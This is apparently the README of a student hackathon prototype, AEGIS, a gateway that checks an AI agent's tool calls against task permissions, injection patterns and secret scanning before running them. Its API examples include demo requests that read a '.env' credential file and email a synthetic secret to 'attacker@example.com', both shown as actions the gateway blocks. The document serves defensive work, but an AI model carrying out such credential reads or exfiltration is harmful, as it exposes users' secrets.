# 🛡️ AEGIS — Live Security Guard for AI Assistants & Tools

<p align="center">
  **A security gateway that inspects AI-agent tool actions before execution.**
</p>

<p align="center">
  PS-CYB-02 · Cybersecurity · Team Paradigm
</p>

<p align="center">
  [Live Dashboard](https://aegis-frontend-tau-ruby.vercel.app/) ·
  [API Documentation](https://aegis-ai-security-gateway-oovj.onrender.com/docs) ·
  [GitHub Repository](https://github.com/Benedict-a11079/AEGIS-AI-Security-Gateway)
</p>

---

## 1. Overview

AI assistants are increasingly capable of interacting with external tools, files, APIs, email systems, and enterprise applications. However, every tool call creates a potential security boundary.

A malicious instruction hidden inside a document, an unauthorized request to access a sensitive file, or an attempt to expose credentials can turn an otherwise useful AI workflow into a security incident.

**AEGIS (AI Execution Guard & Inspection System)** introduces a security gateway between an AI assistant and the tools it wants to use.

Instead of blindly executing an AI-generated action, AEGIS evaluates the proposed action against task permissions, security policies, and threat indicators before allowing or blocking execution.

Its objective is simple:

> Inspect first. Authorize second. Execute only when permitted.

## 2. The Problem

AI agents can interact with systems in ways that traditional chat-based security controls may not adequately protect.

Potential attack scenarios include:

- **Prompt injection:** Malicious instructions embedded in documents or other untrusted content.
- **Unauthorized access:** Attempts to access files or resources outside the task's permitted scope.
- **Credential exposure:** API keys, tokens, or other secrets appearing in tool arguments.
- **Data exfiltration:** Attempts to send sensitive information to unauthorized recipients.
- **Excessive permissions:** Tools being invoked without sufficient task-level authorization.
- **Limited visibility:** Security teams lacking a clear record of what an agent attempted to do.

AEGIS addresses these risks by inspecting proposed actions at the execution boundary.

## 3. Our Approach

AEGIS follows a gateway-based security model.

1. An AI agent proposes a tool action.
2. The action reaches the AEGIS security gateway.
3. The gateway validates the task and tool permissions.
4. Security checks inspect the action and relevant input content.
5. The policy engine makes an ALLOW or BLOCK decision.
6. Only permitted actions reach the sandbox execution adapter.
7. The decision and relevant security events are recorded for investigation.

## 4. System Architecture

```mermaid
flowchart TD
    A[AI Assistant / Agent] --> B[Proposed Tool Action]
    B --> C[AEGIS Security Gateway]

    C --> D[Task Contract Validation]
    D --> E[Security Inspection]

    E --> F[Prompt Injection Detection]
    E --> G[Secret Scanning]
    E --> H[Role and Scope Policy Engine]

    F --> I[Decision Engine]
    G --> I
    H --> I

    I -->|ALLOW| J[Sandbox Execution Adapter]
    I -->|BLOCK| K[Reject Action]

    J --> L[Execution Result]
    K --> M[Security Event]

    L --> N[Audit and ShadowTrace]
    M --> N

    N --> O[Dashboard and Incident Investigation]
```

### Security boundary

AEGIS is intended to sit in the exclusive execution path of the tools it protects. If an agent can bypass the gateway and directly invoke a protected tool, the gateway cannot enforce its policy on that action.

## 5. Core Security Components

### 5.1 Task-Scoped Tool Gateway

The gateway receives tool-call requests and validates them against a previously created task contract.

Task contracts can define:

- Task description
- Allowed tools
- Allowed resources
- Authorized email recipients
- Actor identity
- Role information

The gateway checks whether a requested action belongs to the task's permitted scope.

### 5.2 Role-Based Policy Engine

The policy engine evaluates tool permissions and access restrictions.

Examples:

| Security check | Example decision |
|---|---|
| Authorized tool | ALLOW |
| Tool outside task scope | BLOCK |
| Sensitive `.env` file access | BLOCK |
| Unauthorized email recipient | BLOCK |
| Invalid resource path | BLOCK |

### 5.3 Prompt Injection Detection

The injection detector examines relevant untrusted content for suspicious instruction patterns.

The implementation includes input normalization and checks for indicators such as:

- Attempts to override previous instructions
- Suspicious embedded instructions
- HTML-encoded content
- Hidden instructions in HTML comments
- Unicode and formatting-based obfuscation indicators

This is a pattern-based detection prototype, not a guarantee that every prompt injection attack will be detected.

### 5.4 Secret Scanner

The secret scanner inspects nested tool arguments for potential credentials and sensitive values.

It supports scanning strings within nested dictionaries and lists, identifying matching patterns and redacting detected values.

### 5.5 ShadowTrace and Incident Correlation

ShadowTrace records security-relevant tool-call events and supports incident investigation.

The current implementation supports:

- ALLOW and BLOCK event tracking
- Task-based event correlation
- Risk-level classification
- Incident summaries
- Tool-level event details
- Dashboard activity and incident views

Events correlated by task ID represent a potential related incident; they do not independently prove that the events came from the same attacker.

### 5.6 Threat Intelligence Prototype

The threat intelligence module provides rule-based incident analysis.

Current threat categories include:

- `PROMPT_INJECTION`
- `CREDENTIAL_EXPOSURE`
- `UNAUTHORIZED_ACCESS`
- `DATA_EXFILTRATION`

It can calculate a heuristic risk score, assign a risk level, and provide recommended investigation actions.

**Important:** This is rule-based analysis, not a trained threat-classification model. Risk scores are heuristic indicators, not calibrated probabilities.

## 6. Technology Stack

| Layer | Technology |
|---|---|
| Backend API | Python, FastAPI |
| API validation | Pydantic |
| Backend server | Uvicorn |
| Security logic | Python |
| Testing | Pytest |
| Frontend | React |
| Frontend tooling | Vite |
| Charts | Recharts |
| Icons | Lucide React |
| Backend hosting | Render |
| Frontend hosting | Vercel |

## 7. Dashboard

The AEGIS dashboard provides visibility into security activity and incident information.

**Live dashboard:** https://aegis-frontend-tau-ruby.vercel.app/

Dashboard capabilities include:

- Total security events
- Allowed and blocked action counts
- Critical incident count
- Risk distribution
- Recent activity
- Incident investigation panel
- Event-level details and timeline

The frontend retrieves dashboard information from the backend API.

## 8. API Reference

The backend exposes the following primary endpoints.

| Method | Endpoint | Purpose |
|---|---|---|
| POST | `/api/v1/tasks` | Create a task contract |
| POST | `/api/v1/tool-calls` | Inspect and process a tool call |
| GET | `/api/v1/outbox` | Inspect simulated email delivery |
| GET | `/api/v1/dashboard/overview` | Retrieve dashboard summary |
| GET | `/api/v1/dashboard/activity` | Retrieve recent activity |
| GET | `/api/v1/dashboard/incidents` | Retrieve security incidents |
| GET | `/health` | Health check |
| GET | `/ready` | Readiness check |

**Interactive API documentation:**  
https://aegis-ai-security-gateway-oovj.onrender.com/docs

### Example: Create a task

`POST /api/v1/tasks`

```json
{
  "description": "Summarize client feedback and email manager",
  "allowed_tools": [
    "read_document",
    "send_email"
  ],
  "allowed_resources": [],
  "allowed_recipients": [
    "manager@example.com"
  ],
  "actor": "demo-user",
  "role": "developer"
}
```

Copy the returned `task_id` for subsequent requests.

### Example: Allowed tool call

`POST /api/v1/tool-calls`

```json
{
  "task_id": "PASTE_TASK_ID",
  "tool_name": "read_document",
  "arguments": {
    "name": "client-feedback"
  },
  "actor": "demo-user",
  "role": "developer"
}
```

Expected outcome: `ALLOW`, with `executed: true` when all checks pass.

### Example: Unauthorized file access

```json
{
  "task_id": "PASTE_TASK_ID",
  "tool_name": "read_workspace_file",
  "arguments": {
    "path": ".env"
  },
  "actor": "demo-user",
  "role": "developer"
}
```

Expected outcome: `BLOCK`, with `executed: false`.

### Example: Unauthorized email recipient

```json
{
  "task_id": "PASTE_TASK_ID",
  "tool_name": "send_email",
  "arguments": {
    "to": "attacker@example.com",
    "body": "SYNTHETIC_SECRET_DO_NOT_USE"
  },
  "actor": "demo-user",
  "role": "developer"
}
```

Expected outcome: the gateway blocks the request when policy or secret-scanning checks identify a violation.

## 9. Installation and Local Setup

### Prerequisites

- Python 3.10
- Node.js and npm
- Git
- Visual Studio Code (recommended)

### Clone the repository

```powershell
git clone https://github.com/Benedict-a11079/AEGIS-AI-Security-Gateway.git
cd AEGIS-AI-Security-Gateway
```

### Backend setup

```powershell
cd backend

py -3.10 -m venv .venv

.\.venv\Scripts\Activate.ps1

pip install -r requirements.txt

Copy-Item .env.example .env

uvicorn app.main:app --reload
```

Open:

`http://127.0.0.1:8000/docs`

### Frontend setup

Open a second PowerShell terminal:

```powershell
cd frontend

npm install

npm run dev
```

Open the local Vite URL shown in the terminal, usually:

`http://localhost:5173/`

**Configuration note:** Configure the frontend API base URL to point to the backend instance you intend to use. Do not leave a deployed frontend configured to call `localhost`.

## 10. Testing and Validation

Run backend tests from the backend directory:

```powershell
pytest -q
```

The project development sessions have included tests for:

- Task creation and validation
- Authorized tool execution
- Tool scope enforcement
- Sensitive file access blocking
- Unauthorized email recipient blocking
- Prompt injection indicators
- Secret exposure detection
- Security event recording
- Incident correlation

Record the latest test output before submission so the README reflects the exact result from the final code version.

## 11. Demo Scenarios

The following scenarios demonstrate the gateway's security decisions.

| Scenario | Expected result |
|---|---|
| Read an authorized document | ALLOW |
| Invoke a tool outside task scope | BLOCK |
| Read a sensitive `.env` file | BLOCK |
| Send email to an unauthorized recipient | BLOCK |
| Include a detected secret in tool arguments | BLOCK |
| Supply suspicious prompt-injection content | BLOCK when detected |

The email and document adapters used in the demonstration are sandbox simulations. The email outbox does not send real email.

## 12. Deployment

| Component | Deployment |
|---|---|
| Frontend dashboard | [Vercel](https://aegis-frontend-tau-ruby.vercel.app/) |
| Backend API | [Render](https://aegis-ai-security-gateway-oovj.onrender.com/) |
| Interactive API documentation | [Swagger UI](https://aegis-ai-security-gateway-oovj.onrender.com/docs) |
| Source repository | [GitHub](https://github.com/Benedict-a11079/AEGIS-AI-Security-Gateway) |

## 13. Current Scope and Limitations

AEGIS is a hackathon-stage security gateway prototype. It should not be treated as a production security product.

Current limitations include:

- Task and trace data may be held in memory and can be lost when the service restarts.
- The current role and actor fields are not a substitute for authenticated identity.
- Detection relies on patterns and heuristics and may produce false positives or false negatives.
- Sandbox adapters simulate actions rather than connecting to real enterprise tools.
- Threat intelligence is rule-based rather than a trained AI model.
- The gateway must be placed in the protected tools' execution path to enforce its checks.

These limitations define important areas for further development.

## 14. Future Roadmap

Potential next steps include:

- Persistent task contracts and security-event storage
- Strong authentication and identity-based authorization
- More robust policy configuration
- Improved prompt-injection detection and evaluation
- Expanded secret detection coverage
- More advanced incident correlation
- Real connector integrations with explicit approval controls
- Canary-based detection and response workflows
- Security benchmarking against representative attack datasets
- Deployment hardening, monitoring, and audit retention

## 15. Security References

The project draws on concepts and guidance from:

- [OWASP Top 10 for Large Language Model Applications](https://genai.owasp.org/llm-top-10/)
- [OWASP GenAI Security Project](https://genai.owasp.org/)
- [NIST AI Risk Management Framework](https://www.nist.gov/itl/ai-risk-management-framework)
- [FastAPI Documentation](https://fastapi.tiangolo.com/)
- [React Documentation](https://react.dev/)
- [Vite Documentation](https://vite.dev/)

These references provide background and guidance; listing them does not imply that AEGIS is certified or compliant with any framework.

## 16. Team

**Team Paradigm**  
Saveetha Engineering College

| Member |
|---|
| A. Benedict Fernando |
| Alapati Kranthi Kiran |
| Hemanth Kumar |
| Akshaya Sree |
| Rithvik |

## 17. Demonstration Video

**Project demonstration:** [Add the final demo video link here]

The demonstration should show the gateway inspecting a permitted action, blocking an unauthorized action, identifying a suspicious request, and displaying the resulting activity in the dashboard.

---

<p align="center">
  **AEGIS — Secure the action, not just the conversation.**
</p>

<p align="center">
  Built by Team Paradigm · PS-CYB-02
</p>
